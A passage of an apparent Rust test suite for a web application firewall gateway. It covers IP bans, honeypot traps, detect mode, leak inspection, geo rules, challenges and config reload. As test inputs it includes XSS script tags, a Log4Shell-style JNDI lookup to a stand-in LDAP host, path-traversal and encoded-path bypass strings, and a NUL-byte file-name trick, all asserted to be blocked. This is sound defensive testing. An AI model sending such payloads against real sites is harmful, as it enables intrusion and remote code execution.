async fn repeat_offenders_and_trap_visitors_get_banned() {
    let gw = start_gateway(
        "[bans]\nthreshold = 3\nwindow_secs = 60\nban_secs = 300\n[traps]\npaths = [\"/wp-login.php\"]\n[waf]\ninspect_body_bytes = 65536\n",
    )
    .await;
    // three WAF blocks → banned; then even a clean request is refused
    let attacker = ("x-forwarded-for", "203.0.113.50");
    for _ in 0..3 {
        let r = send(
            gw.addr,
            "GET",
            "/s?q=%3Cscript%3Ealert(1)%3C/script%3E",
            &[attacker],
            "",
        )
        .await;
        assert_eq!(r.status, StatusCode::FORBIDDEN);
    }
    assert_eq!(
        send(gw.addr, "GET", "/shop", &[attacker], "").await.status,
        StatusCode::FORBIDDEN
    );
    // bodies too large to inspect (past 64 KiB here: `max_body_bytes` is under the 128 KiB
    // default) are refused each time, but that is no sign of an attack: those blocks don't ban
    let poster = ("x-forwarded-for", "203.0.113.52");
    let json = ("content-type", "application/json");
    let big = format!(r#"{{"body":"{}"}}"#, "word ".repeat(14_000));
    for _ in 0..4 {
        let r = send(gw.addr, "POST", "/api/posts", &[poster, json], &big).await;
        assert_eq!(r.status, StatusCode::FORBIDDEN, "{}", r.body);
    }
    let list = send(gw.admin, "GET", "/bans", &[], "").await;
    assert!(!list.body.contains("203.0.113.52"), "{}", list.body);
    // one visit to a trap → banned at once
    let prober = ("x-forwarded-for", "203.0.113.51");
    assert_eq!(
        send(gw.addr, "GET", "/wp-login.php", &[prober], "")
            .await
            .status,
        StatusCode::FORBIDDEN
    );
    assert_eq!(
        send(gw.addr, "GET", "/shop", &[prober], "").await.status,
        StatusCode::FORBIDDEN
    );
    // admin: list and unban
    let list = send(gw.admin, "GET", "/bans", &[], "").await;
    assert!(
        list.body.contains("203.0.113.50") && list.body.contains("honeypot trap /wp-login.php"),
        "{}",
        list.body
    );
    let r = send(gw.admin, "POST", "/bans/unban?ip=203.0.113.51", &[], "").await;
    assert_eq!(r.status, StatusCode::OK);
    assert_eq!(
        send(gw.addr, "GET", "/shop", &[prober], "").await.status,
        StatusCode::OK
    );
    assert_eq!(
        send(gw.admin, "GET", "/bans/unban?ip=1.2.3.4", &[], "")
            .await
            .status,
        StatusCode::METHOD_NOT_ALLOWED
    );
}

/// The status of a request written byte for byte (hyper's client refuses to send a header
/// value outside visible ASCII; a real client is free to).
async fn status_of_bytes(addr: SocketAddr, request: &[u8]) -> u16 {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let mut s = tokio::net::TcpStream::connect(addr).await.unwrap();
    s.write_all(request).await.unwrap();
    let mut buf = Vec::new();
    s.read_to_end(&mut buf).await.unwrap();
    let head = String::from_utf8_lossy(&buf);
    head.split(' ')
        .nth(1)
        .and_then(|c| c.parse().ok())
        .unwrap_or_else(|| panic!("{head}"))
}

/// Found by the OWASP CRS tests run through go-ftw (941110-8): a header whose value held
/// one byte outside visible ASCII was left out of WAF inspection altogether.
#[tokio::test]
async fn a_non_ascii_byte_does_not_hide_a_header_from_the_waf() {
    let gw = start_gateway("[bans]\nenabled = false\n").await;
    let get = |headers: &[u8]| {
        let mut r = b"GET /shop HTTP/1.1\r\nHost: x\r\nConnection: close\r\n".to_vec();
        r.extend_from_slice(headers);
        r.extend_from_slice(b"\r\n");
        r
    };
    // names and words in other languages are not attacks (asked first, from an address
    // of its own: the blocks below are the attacker's)
    let benign = get(
        "X-Forwarded-For: 203.0.113.77\r\nCookie: name=Zo\u{eb}; city=K\u{f6}ln\r\nUser-Agent: Mozilla/5.0 (\u{4e2d}\u{6587})\r\n"
            .as_bytes(),
    );
    assert_eq!(status_of_bytes(gw.addr, &benign).await, 200);
    // the attacks alone are blocked ...
    let xss = b"Cookie: a=<script>alert(1)</script>";
    let jndi = b"User-Agent: ${jndi:ldap://x.example/a}";
    for attack in [&xss[..], &jndi[..]] {
        let r = get(&[attack, b"\r\n"].concat());
        assert_eq!(status_of_bytes(gw.addr, &r).await, 403);
    }
    // ... and still are with UTF-8 (a fullwidth `<`, an `e` acute), a Latin-1 byte or a
    // byte that is no UTF-8 at all in the same header
    for tail in [
        "; b=\u{ff1c}".as_bytes(),
        "\u{e9}".as_bytes(),
        b"\xe9",
        b"\xff\xfe",
    ] {
        for attack in [&xss[..], &jndi[..]] {
            let r = get(&[attack, tail, b"\r\n"].concat());
            assert_eq!(
                status_of_bytes(gw.addr, &r).await,
                403,
                "{:?} + {tail:?}",
                String::from_utf8_lossy(attack)
            );
        }
    }
    // a body is still read as its type says when the type carries such a byte
    let body = br#"{"q":"<script>alert(1)</script>"}"#;
    let mut post = format!(
        "POST /api HTTP/1.1\r\nHost: x\r\nConnection: close\r\nContent-Length: {}\r\nContent-Type: application/json; note=",
        body.len()
    )
    .into_bytes();
    post.extend_from_slice(b"\xe9\r\n\r\n");
    post.extend_from_slice(body);
    assert_eq!(status_of_bytes(gw.addr, &post).await, 403);
}

/// Live finding A-5: in detect mode a scanner's blocks were logged one by one and the ban
/// they add up to was neither made nor noted.
#[tokio::test]
async fn detect_mode_notes_the_ban_it_would_make_and_bans_no_one() {
    let dir = std::env::temp_dir().join(format!("pg_gw_wouldban_{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let log = dir.join("decisions.jsonl");
    let _ = std::fs::remove_file(&log);
    let gw = start_gateway(&format!(
        "mode = \"detect\"\n[bans]\nthreshold = 3\nwindow_secs = 60\nban_secs = 300\n[log]\ndecisions = \"{}\"",
        log.display()
    ))
    .await;
    let scanner = ("x-forwarded-for", "203.0.113.60");
    for _ in 0..5 {
        let r = send(
            gw.addr,
            "GET",
            "/s?q=%3Cscript%3Ealert(1)%3C/script%3E",
            &[scanner],
            "",
        )
        .await;
        assert_eq!(r.status, StatusCode::OK, "detect mode never interferes");
    }
    assert_eq!(
        send(gw.addr, "GET", "/shop", &[scanner], "").await.status,
        StatusCode::OK
    );
    let list = send(gw.admin, "GET", "/bans", &[], "").await;
    assert!(!list.body.contains("203.0.113.60"), "{}", list.body);
    // (the clean request is allowed, so it is not logged)
    let lines = log_lines(&log, 5).await;
    assert_eq!(lines.len(), 5, "{lines:?}");
    let noted: Vec<bool> = lines
        .iter()
        .map(|v| {
            v["pattern_guard"]["reasons"]
                .as_array()
                .unwrap()
                .iter()
                .any(|r| r == "would ban for 300s")
        })
        .collect();
    // the third block; the two after it fall inside the ban it would have made
    assert_eq!(noted, [false, false, true, false, false], "{lines:?}");
    assert!(
        lines
            .iter()
            .all(|v| v["pattern_guard"]["enforced"] == false)
    );
}

#[tokio::test]
async fn a_trap_a_browser_fetches_for_a_page_is_logged_not_banned() {
    let dir = std::env::temp_dir().join(format!("pg_gw_trap_page_{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let log = dir.join("decisions.jsonl");
    let _ = std::fs::remove_file(&log);
    let gw = start_gateway(&format!(
        "[traps]\npaths = [\"/wp-login.php\"]\n[log]\ndecisions = \"{}\"",
        log.display()
    ))
    .await;
    // `<img src=/wp-login.php>` in a comment: every viewer's browser fetches it; the
    // path posted in a chat, fetched by its previewer
    let image = [
        ("x-forwarded-for", "203.0.113.55"),
        ("sec-fetch-site", "same-origin"),
        ("sec-fetch-dest", "image"),
    ];
    let preview = [
        ("x-forwarded-for", "203.0.113.56"),
        (
            "user-agent",
            "Mozilla/5.0 (compatible; Discordbot/2.0; +https://discordapp.com)",
        ),
    ];
    // forwarded, or challenged by the behavioural engine (a new client on a probe path),
    // never blocked
    let not_blocked =
        |r: &Resp| r.status == StatusCode::OK || r.body.contains("challenge_required");
    for h in [&image[..], &preview[..]] {
        let r = send(gw.addr, "GET", "/wp-login.php", h, "").await;
        assert!(not_blocked(&r), "{h:?}: {}", r.body);
        let ip = h[0];
        let r = send(gw.addr, "GET", "/shop", &[ip], "").await;
        assert!(not_blocked(&r), "not banned: {h:?}: {}", r.body);
    }
    let bans = send(gw.admin, "GET", "/bans", &[], "").await.body;
    assert!(!bans.contains("203.0.113.5"), "{bans}");
    let lines = log_lines(&log, 2).await;
    let reasons: Vec<&str> = (lines.iter())
        .flat_map(|v| v["pattern_guard"]["reasons"].as_array().unwrap().iter())
        .filter_map(|r| r.as_str())
        .collect();
    for want in [
        "trap-log:/wp-login.php (sec-fetch-site=same-origin)",
        "trap-log:/wp-login.php (previewer)",
    ] {
        assert!(reasons.contains(&want), "{want}: {reasons:?}");
    }
    // a scanner probing the path is banned at once, as before
    let probe = [
        ("x-forwarded-for", "192.0.2.57"),
        ("user-agent", "curl/8.5.0"),
    ];
    let r = send(gw.addr, "GET", "/wp-login.php", &probe, "").await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    let bans = send(gw.admin, "GET", "/bans", &[], "").await.body;
    assert!(bans.contains("192.0.2.57"), "{bans}");
    let _ = std::fs::remove_dir_all(&dir);
}

#[tokio::test]
async fn protocol_enforcement_uses_the_right_status_codes() {
    let gw = start_gateway(
        "[protocol]\nmax_url_bytes = 200\nrestricted_extensions = [\".bak\", \".sql\"]\n",
    )
    .await;
    assert_eq!(
        send(gw.addr, "TRACE", "/", &[], "").await.status,
        StatusCode::METHOD_NOT_ALLOWED
    );
    let long = format!("/search?q={}", "a".repeat(300));
    assert_eq!(
        send(gw.addr, "GET", &long, &[], "").await.status,
        StatusCode::URI_TOO_LONG
    );
    assert_eq!(
        send(gw.addr, "GET", "/backup/site.bak", &[], "")
            .await
            .status,
        StatusCode::FORBIDDEN
    );
    let r = send(gw.addr, "GET", "/download?file=a.php%00.png", &[], "").await;
    assert_eq!(r.status, StatusCode::BAD_REQUEST);
    assert!(r.body.contains("NUL byte"), "{}", r.body);
    assert_eq!(
        send(gw.addr, "GET", "/fine", &[], "").await.status,
        StatusCode::OK
    );
    let m = send(gw.admin, "GET", "/metrics", &[], "").await;
    assert!(
        m.body
            .contains("pattern_guard_blocked_total{layer=\"protocol\"} 4"),
        "{}",
        m.body
    );
}

#[tokio::test]
async fn responses_get_security_headers() {
    let gw =
        start_gateway("[response_headers]\ncontent_security_policy = \"default-src 'self'\"\n")
            .await;
    let r = send(gw.addr, "GET", "/", &[], "").await;
    assert_eq!(r.status, StatusCode::OK);
    assert_eq!(r.headers["x-content-type-options"], "nosniff");
    assert_eq!(r.headers["x-frame-options"], "SAMEORIGIN");
    assert_eq!(r.headers["content-security-policy"], "default-src 'self'");
}

#[tokio::test]
async fn data_leaks_are_blocked_or_logged() {
    let gw = start_gateway("[response_inspection]\nenabled = true\nmax_bytes = 4096\n").await;
    let r = send(gw.addr, "GET", "/leak", &[("accept", "text/html")], "").await;
    assert_eq!(r.status, StatusCode::INTERNAL_SERVER_ERROR);
    assert!(
        !r.body.contains("SQL syntax"),
        "leak must not reach the client"
    );
    assert!(r.body.contains("Something went wrong"));
    // a long response: the start is inspected, the leak is still caught
    let r = send(gw.addr, "GET", "/leak?pad=50000", &[], "").await;
    assert_eq!(r.status, StatusCode::INTERNAL_SERVER_ERROR);
    // non-leaking responses pass through intact
    let r = send(gw.addr, "GET", "/fine", &[], "").await;
    assert!(r.body.starts_with("upstream GET /fine"));
    let m = send(gw.admin, "GET", "/metrics", &[], "").await;
    assert!(
        m.body
            .contains("pattern_guard_blocked_total{layer=\"data_leak\"} 2"),
        "{}",
        m.body
    );

    let logging = start_gateway(
        "[response_inspection]\nenabled = true\naction = \"log\"\nmax_bytes = 4096\n",
    )
    .await;
    let r = send(logging.addr, "GET", "/leak?pad=20000", &[], "").await;
    assert_eq!(
        r.status,
        StatusCode::OK,
        "log mode passes the response through"
    );
    assert_eq!(
        r.body.len(),
        "<html><body>You have an error in your SQL syntax; check the manual</body></html>".len()
            + 20000,
        "body intact across the inspection window"
    );
}

/// A body fed by a channel: each message is a chunk, or an error that breaks the answer
/// off; it ends when the sender is dropped.
struct Fed(tokio::sync::mpsc::UnboundedReceiver<Result<Bytes, std::io::Error>>);

impl hyper::body::Body for Fed {
    type Data = Bytes;
    type Error = std::io::Error;
    fn poll_frame(
        self: std::pin::Pin<&mut Self>,
        cx: &mut std::task::Context<'_>,
    ) -> std::task::Poll<Option<Result<hyper::body::Frame<Bytes>, std::io::Error>>> {
        (self.get_mut().0.poll_recv(cx)).map(|m| m.map(|r| r.map(hyper::body::Frame::data)))
    }
}

type Feeds = Arc<
    std::sync::Mutex<
        Vec<(
            String,
            tokio::sync::mpsc::UnboundedSender<Result<Bytes, std::io::Error>>,
        )>,
    >,
>;

/// The first bytes of a held answer, sent at once.
const HELD: usize = 3000;

/// A page that leaks a database error, `pad` bytes longer than the error.
fn leak_page(pad: usize) -> String {
    format!(
        "<html><body>You have an error in your SQL syntax; check the manual{}</body></html>",
        "x".repeat(pad)
    )
}

/// An application whose `/held/<name>` answers (text) send `HELD` bytes (`<name>`
/// repeated) at once and the rest when the test says so, through the sender kept in
/// `feeds`; `/leak/<pad>` answers `leak_page(pad)` at once.
async fn start_holding_upstream(feeds: Feeds) -> SocketAddr {
    type Answer = http_body_util::combinators::BoxBody<Bytes, std::io::Error>;
    let l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = l.local_addr().unwrap();
    tokio::spawn(async move {
        loop {
            let (s, _) = l.accept().await.unwrap();
            let feeds = feeds.clone();
            tokio::spawn(async move {
                let svc = service_fn(move |req: Request<hyper::body::Incoming>| {
                    let feeds = feeds.clone();
                    async move {
                        let path = req.uri().path().to_string();
                        let (body, ctype): (Answer, _) =
                            if let Some(name) = path.strip_prefix("/held/") {
                                let (tx, rx) = tokio::sync::mpsc::unbounded_channel();
                                let first = name.repeat(HELD / name.len());
                                tx.send(Ok(Bytes::from(first))).unwrap();
                                feeds.lock().unwrap().push((name.to_string(), tx));
                                (Fed(rx).boxed(), "text/plain")
                            } else {
                                let pad = path.trim_start_matches("/leak/").parse().unwrap_or(0);
                                let page = Full::new(Bytes::from(leak_page(pad)));
                                (page.map_err(|e| match e {}).boxed(), "text/html")
                            };
                        let mut r = Response::new(body);
                        r.headers_mut()
                            .insert("content-type", ctype.parse().unwrap());
                        Ok::<_, Infallible>(r)
                    }
                });
                let _ = http1::Builder::new()
                    .serve_connection(TokioIo::new(s), svc)
                    .await;
            });
        }
    });
    addr
}

#[tokio::test]
async fn answers_over_the_response_budget_pass_unread_and_the_budget_comes_back() {
    let feeds = Feeds::default();
    let up = start_holding_upstream(feeds.clone()).await;
    // three held answers of 3000 bytes fill the budget (each is read up to 4096 bytes)
    let gw = start_gateway_for(
        up,
        "[response_inspection]\nenabled = true\nmax_bytes = 4096\n[limits]\nmax_buffered_response_bytes = 9000\n",
    )
    .await;
    let m = gw.state.runtime.metrics.clone();
    let used = || m.buffered_response_bytes.load(Ordering::SeqCst);
    let addr = gw.addr;
    let get =
        |path: &'static str| tokio::spawn(async move { send(addr, "GET", path, &[], "").await });
    let held = [get("/held/a"), get("/held/b"), get("/held/gone")];
    wait_for("three answers read up to the budget", || used() == 9000).await;

    // more large answers while they are in progress: each would be blocked for its leak,
    // but there is no room to read it, so it passes unread, whole and unchanged
    let over: Vec<_> = (0..3).map(|_| get("/leak/20000")).collect();
    for r in over {
        let r = r.await.unwrap();
        assert_eq!(r.status, StatusCode::OK, "{}", r.body);
        assert!(r.body == leak_page(20_000), "byte-identical");
    }
    assert_eq!(m.unread_inspection.load(Ordering::SeqCst), 3);
    assert_eq!(used(), 9000, "the answers being read keep their share");

    // the held answers end (one breaks off): read whole within the budget, inspected
    for (name, tx) in feeds.lock().unwrap().drain(..) {
        if name == "gone" {
            tx.send(Err(std::io::Error::other("the application crashed")))
                .unwrap();
        }
    }
    let [a, b, gone] = held;
    let (a, b, gone) = (a.await.unwrap(), b.await.unwrap(), gone.await.unwrap());
    assert_eq!((a.status, a.body), (StatusCode::OK, "a".repeat(HELD)));
    assert_eq!((b.status, b.body), (StatusCode::OK, "b".repeat(HELD)));
    assert_eq!(gone.status, StatusCode::BAD_GATEWAY);
    wait_for("the budget given back", || used() == 0).await;

    // with room again, an answer is read and its leak caught
    let r = send(gw.addr, "GET", "/leak/20000", &[], "").await;
    assert_eq!(r.status, StatusCode::INTERNAL_SERVER_ERROR);
    assert!(!r.body.contains("SQL syntax"), "{}", r.body);
    assert_eq!(used(), 0);
    let metrics = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    for line in [
        "pattern_guard_unread_responses_total{reader=\"inspection\"} 3",
        "pattern_guard_unread_responses_total{reader=\"deception\"} 0",
        "pattern_guard_blocked_total{layer=\"data_leak\"} 1",
    ] {
        assert!(metrics.contains(line), "{line}\n{metrics}");
    }
}

#[tokio::test]
async fn country_policy_and_country_rules() {
    let dir = std::env::temp_dir().join(format!("pg_gw_geo_{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let csv = dir.join("countries.csv");
    std::fs::write(
        &csv,
        "1.0.0.0,1.0.0.255,AU\n5.0.0.0,5.255.255.255,DE\n203.0.113.0,203.0.113.255,XX\n",
    )
    .unwrap();
    let gw = start_gateway(&format!(
        "[geo]\ndatabase = \"{}\"\ndeny_countries = [\"XX\"]\nchallenge_countries = [\"DE\"]\n[[rules]]\nname = \"no admin from AU\"\npath = \"/admin\"\ncountries = [\"au\"]\naction = \"block\"\n",
        csv.display()
    ))
    .await;
    let xff = |ip: &'static str| ("x-forwarded-for", ip);
    assert_eq!(
        send(gw.addr, "GET", "/", &[xff("203.0.113.9")], "")
            .await
            .status,
        StatusCode::FORBIDDEN
    );
    let de = send(gw.addr, "GET", "/", &[xff("5.1.1.1")], "").await;
    assert!(de.body.contains("challenge_required"), "{}", de.body);
    assert_eq!(
        send(gw.addr, "GET", "/admin", &[xff("1.0.0.5")], "")
            .await
            .status,
        StatusCode::FORBIDDEN
    );
    assert_eq!(
        send(gw.addr, "GET", "/shop", &[xff("1.0.0.5")], "")
            .await
            .status,
        StatusCode::OK
    );
    assert_eq!(
        send(gw.addr, "GET", "/", &[xff("198.51.100.1")], "")
            .await
            .status,
        StatusCode::OK,
        "unknown country passes"
    );

    let cfg = GatewayConfig::from_toml_str(
        "upstream = \"http://127.0.0.1:1\"\n[geo]\ndeny_countries = [\"XX\"]\n",
    )
    .unwrap();
    let err = pattern_guard_gateway::build_state(cfg)
        .err()
        .expect("needs a database");
    assert!(err.contains("[geo] database"), "{err}");
}

/// Paths the application decodes (`%61dmin`, `%2E`, `..;`, `//`, upper case) can't walk
/// around protections, and can't move a request into an exemption (security review F1).
#[tokio::test]
async fn encoded_paths_cannot_walk_around_policies() {
    let gw = start_gateway(
        r#"
[waf]
exclude_paths = ["/health"]
[protocol]
restricted_extensions = [".sql"]
[traps]
paths = ["/wp-admin"]
ban_secs = 1
[[rules]]
name = "no admin"
path = "/admin"
action = "block"
[[rules]]
name = "public static files"
path = "/static/"
action = "allow"
"#,
    )
    .await;
    let xss = "x=%3Cscript%3Ealert(1)%3C%2Fscript%3E";
    for (n, path) in [
        "/%61dmin/secret",
        "/ADMIN/secret",
        "//admin/secret",
        "/x/../admin/secret",
        "/admin;x=1/secret",
    ]
    .iter()
    .enumerate()
    {
        let ip = format!("203.0.113.{}", 30 + n);
        let r = send(gw.addr, "GET", path, &[("x-forwarded-for", &ip)], "").await;
        assert_eq!(r.status, StatusCode::FORBIDDEN, "{path}: {}", r.body);
    }
    for path in ["/dump%2Esql", "/dump.SQL", "/dump.sql;v=1"] {
        let r = send(
            gw.addr,
            "GET",
            path,
            &[("x-forwarded-for", "203.0.113.40")],
            "",
        )
        .await;
        assert_eq!(r.status, StatusCode::FORBIDDEN, "{path}: {}", r.body);
    }
    // an exemption needs the raw and the canonical path: the WAF still sees these
    for path in ["/health/..;/app", "/health/%2e%2e/app", "/static/../app"] {
        let target = format!("{path}?{xss}");
        let r = send(
            gw.addr,
            "GET",
            &target,
            &[("x-forwarded-for", "203.0.113.41")],
            "",
        )
        .await;
        assert_eq!(r.status, StatusCode::FORBIDDEN, "{path}: {}", r.body);
    }
    // real exemptions still work
    let r = send(
        gw.addr,
        "GET",
        &format!("/health/live?{xss}"),
        &[("x-forwarded-for", "203.0.113.42")],
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.body);
    // a trap hit through an encoded path still bans
    let r = send(
        gw.addr,
        "GET",
        "/%77p-admin/",
        &[("x-forwarded-for", "203.0.113.43")],
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::FORBIDDEN, "{}", r.body);
    assert!(
        r.body.contains("request_id") || r.body.contains("blocked"),
        "{}",
        r.body
    );
}

/// A browser form POST that meets a challenge can continue: same-origin forms are sent
/// again after the proof of work, cross-site ones never are (that would defeat CSRF
/// protection), and API clients keep the JSON answer.
#[tokio::test]
async fn challenged_form_posts_can_continue() {
    let gw = start_gateway(
        r#"
[[rules]]
name = "challenge logins"
path = "/signin"
methods = ["POST"]
action = "challenge"
"#,
    )
    .await;
    let xff = ("x-forwarded-for", "203.0.113.77");
    let html = ("accept", "text/html");
    let form = ("content-type", "application/x-www-form-urlencoded");
    let body = "user=anna&pass=p%40ss&note=Tom+%26+Jerry+%3C3";

    let page = send(
        gw.addr,
        "POST",
        "/signin?ok=1",
        &[xff, html, form, ("sec-fetch-site", "same-origin")],
        body,
    )
    .await;
    assert_eq!(page.status, StatusCode::FORBIDDEN);
    assert!(page.body.contains("id=\"pg-resubmit\""), "{}", page.body);
    assert!(page.body.contains("name=\"user\" value=\"anna\""));
    assert!(
        page.body
            .contains("name=\"note\" value=\"Tom &amp; Jerry &lt;3\"")
    );

    // solve it the way the page does, then fetch the cookie with j=1
    let vars = &page.body[page.body.find("var N=").unwrap()..];
    let nonce = between(vars, "var N=\"", "\"");
    let e = between(vars, ",E=", ",");
    let d: u32 = between(vars, ",D=", ",").parse().unwrap();
    let s = between(vars, ",S=\"", "\"");
    let counter = (0u64..)
        .find(|c| {
            let h = Sha256::digest(format!("{nonce}:{c}").as_bytes());
            pattern_guard_gateway::challenge::leading_zero_bits(&h) >= d
        })
        .unwrap();
    let verify = format!("/.pattern-guard/verify?n={nonce}&e={e}&d={d}&s={s}&c={counter}&j=1");
    let v = send(gw.addr, "GET", &verify, &[xff], "").await;
    assert_eq!(v.status, StatusCode::NO_CONTENT);
    assert!(v.headers.get("location").is_none());
    let cookie = v
        .headers
        .get("set-cookie")
        .unwrap()
        .to_str()
        .unwrap()
        .split(';')
        .next()
        .unwrap()
        .to_string();

    // the re-sent form now reaches the application
    let resent = send(
        gw.addr,
        "POST",
        "/signin?ok=1",
        &[xff, html, form, ("cookie", &cookie)],
        body,
    )
    .await;
    assert_eq!(resent.status, StatusCode::OK, "{}", resent.body);

    // a cross-site POST gets the page but nothing to re-send
    let cross = send(
        gw.addr,
        "POST",
        "/signin",
        &[
            ("x-forwarded-for", "203.0.113.78"),
            html,
            form,
            ("sec-fetch-site", "cross-site"),
        ],
        body,
    )
    .await;
    assert_eq!(cross.status, StatusCode::FORBIDDEN);
    assert!(cross.body.contains("not a bot") && !cross.body.contains("id=\"pg-resubmit\""));

    // API clients keep the JSON answer
    let api = send(
        gw.addr,
        "POST",
        "/signin",
        &[("x-forwarded-for", "203.0.113.79"), form],
        body,
    )
    .await;
    assert!(api.body.contains("challenge_required"));
}

/// Reads one response from a raw connection; returns the status.
async fn raw_status(s: &mut tokio::net::TcpStream) -> u16 {
    use tokio::io::AsyncReadExt;
    let mut buf = Vec::new();
    let mut tmp = [0u8; 4096];
    let head_end = loop {
        let n = s.read(&mut tmp).await.unwrap();
        assert!(n > 0, "connection closed before a response");
        buf.extend_from_slice(&tmp[..n]);
        if let Some(i) = buf.windows(4).position(|w| w == b"\r\n\r\n") {
            break i + 4;
        }
    };
    let head = String::from_utf8_lossy(&buf[..head_end]).to_ascii_lowercase();
    let len: usize = head
        .lines()
        .find_map(|l| l.strip_prefix("content-length:"))
        .map_or(0, |v| v.trim().parse().unwrap());
    while buf.len() < head_end + len {
        let n = s.read(&mut tmp).await.unwrap();
        assert!(n > 0);
        buf.extend_from_slice(&tmp[..n]);
    }
    head[9..12].parse().unwrap()
}

/// Waits up to 3 s for `done`.
async fn wait_for(what: &str, done: impl Fn() -> bool) {
    for _ in 0..300 {
        if done() {
            return;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    panic!("timed out waiting for {what}");
}

#[tokio::test]
async fn config_reload_applies_to_the_next_request_and_spares_those_in_flight() {
    use tokio::io::AsyncWriteExt;
    let gw = start_gateway("").await;
    assert_eq!(
        send(gw.addr, "GET", "/reports/1", &[], "").await.status,
        StatusCode::OK
    );
    let m = gw.state.runtime.metrics.clone();
    // an upload in progress: its head and half of its body have arrived
    let mut s = tokio::net::TcpStream::connect(gw.addr).await.unwrap();
    s.write_all(b"POST /reports/upload HTTP/1.1\r\nhost: x\r\ncontent-length: 8\r\n\r\nhalf")
        .await
        .unwrap();
    wait_for("the first half of the body", || {
        m.buffered_body_bytes.load(Ordering::SeqCst) == 4
    })
    .await;
    // a request already decided and forwarded, waiting on the application
    let addr = gw.addr;
    let waiting =
        tokio::spawn(async move { send(addr, "GET", "/reports/2?sleep_ms=600", &[], "").await });
    wait_for("the forward", || m.requests.load(Ordering::SeqCst) == 2).await;

    // reload with a rule that would block both
    let rules = GatewayConfig::from_toml_str(
        "upstream = \"http://127.0.0.1:1\"\n[[rules]]\nname = \"no reports\"\npath = \"/reports\"\naction = \"block\"\n",
    )
    .unwrap()
    .rules;
    let mut cfg = gw.state.compiled().cfg.clone();
    cfg.rules = rules;
    let done = pattern_guard_gateway::reload(&gw.state, cfg).unwrap();
    assert!(done.kept.is_empty(), "{:?}", done.kept);

    // the next request sees it …
    let r = send(gw.addr, "GET", "/reports/3", &[], "").await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    // … the one waiting on the application finishes with the config it was judged on …
    assert_eq!(waiting.await.unwrap().status, StatusCode::OK);
    // … the upload is judged on the config current when its body is complete …
    s.write_all(b"rest").await.unwrap();
    assert_eq!(raw_status(&mut s).await, 403);
    // … and its connection stays open
    s.write_all(b"GET /reports/4 HTTP/1.1\r\nhost: x\r\n\r\n")
        .await
        .unwrap();
    assert_eq!(raw_status(&mut s).await, 403);

    // an invalid config is refused and the running one stays
    let mut bad = gw.state.compiled().cfg.clone();
    bad.rate_limits = GatewayConfig::from_toml_str(
        "upstream = \"http://127.0.0.1:1\"\n[[rate_limits]]\nname = \"x\"\nkey = \"nope\"\nrequests = 1\nper_secs = 1\n",
    )
    .unwrap()
    .rate_limits;
    let e = pattern_guard_gateway::reload(&gw.state, bad).unwrap_err();
    assert!(e.contains("rate limit \"x\""), "{e}");
    assert_eq!(
        send(gw.addr, "GET", "/reports/5", &[], "").await.status,
        StatusCode::FORBIDDEN
    );
    let metrics = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    assert!(metrics.contains("pattern_guard_config_reloads_total{result=\"ok\"} 1"));
    assert!(metrics.contains("pattern_guard_config_reloads_total{result=\"error\"} 1"));
}

/// Upstream whose `/slow` answers only once `release` is notified (it reports each such
/// request on `arrived`); every other path answers at once.
async fn start_slow_upstream(
    arrived: tokio::sync::mpsc::UnboundedSender<()>,
    release: Arc<tokio::sync::Notify>,
) -> SocketAddr {
    let l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = l.local_addr().unwrap();
    tokio::spawn(async move {
        loop {
            let (s, _) = l.accept().await.unwrap();
            let (arrived, release) = (arrived.clone(), release.clone());
            tokio::spawn(async move {
                let svc = service_fn(move |req: Request<hyper::body::Incoming>| {
                    let (arrived, release) = (arrived.clone(), release.clone());
                    async move {
                        if req.uri().path() == "/slow" {
                            let _ = arrived.send(());
                            release.notified().await;
                            return Ok::<_, Infallible>(Response::new(Full::new(Bytes::from(
                                "slow done",
                            ))));
                        }
                        Ok(Response::new(Full::new(Bytes::from("fast"))))
                    }
                });
                let _ = http1::Builder::new()
                    .serve_connection(TokioIo::new(s), svc)
                    .await;
            });
        }
    });
    addr
}

/// The whole gateway (`run_until`): its address, the trigger that starts the graceful
/// shutdown, and the task that ends when the shutdown is done.
async fn run_gateway(
    toml: &str,
) -> (
    SocketAddr,
    tokio::sync::oneshot::Sender<()>,
    tokio::task::JoinHandle<Result<(), String>>,
) {
    let cfg = GatewayConfig::from_toml_str(toml).unwrap();
    let l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = l.local_addr().unwrap();
    let (stop, stopped) = tokio::sync::oneshot::channel::<()>();
    let server = tokio::spawn(pattern_guard_gateway::run_until(
        cfg,
        None,
        l,
        None,
        async {
            let _ = stopped.await;
        },
    ));
    (addr, stop, server)
}

/// Polls until connecting to `addr` is refused (the listener is closed).
async fn wait_until_refused(addr: SocketAddr) {
    let refused = async {
        while tokio::net::TcpStream::connect(addr).await.is_ok() {
            tokio::time::sleep(Duration::from_millis(5)).await;
        }
    };
    tokio::time::timeout(Duration::from_secs(5), refused)
        .await
        .expect("the listener closes when the shutdown starts");
}

#[tokio::test]
async fn graceful_shutdown_lets_requests_in_progress_finish() {
    let (arrived_tx, mut arrived) = tokio::sync::mpsc::unbounded_channel();
    let release = Arc::new(tokio::sync::Notify::new());
    let up = start_slow_upstream(arrived_tx, release.clone()).await;
    let log = std::env::temp_dir().join(format!("pg-e2e-shutdown-{}.jsonl", std::process::id()));
    let _ = std::fs::remove_file(&log);
    let (addr, stop, server) = run_gateway(&format!(
        "upstream = \"http://{up}\"\nmode = \"detect\"\n[limits]\nshutdown_grace_secs = 10\n[log]\ndecisions = {:?}\ninclude_allowed = true\n",
        log.display().to_string()
    ))
    .await;

    // an idle keep-alive connection must not hold the shutdown up
    let keep_alive = Client::builder(TokioExecutor::new()).build_http::<Full<Bytes>>();
    let r = keep_alive
        .get(format!("http://{addr}/fast").parse().unwrap())
        .await
        .unwrap();
    assert_eq!(r.status(), StatusCode::OK);
    r.into_body().collect().await.unwrap();

    let slow = tokio::spawn(send(addr, "GET", "/slow", &[], ""));
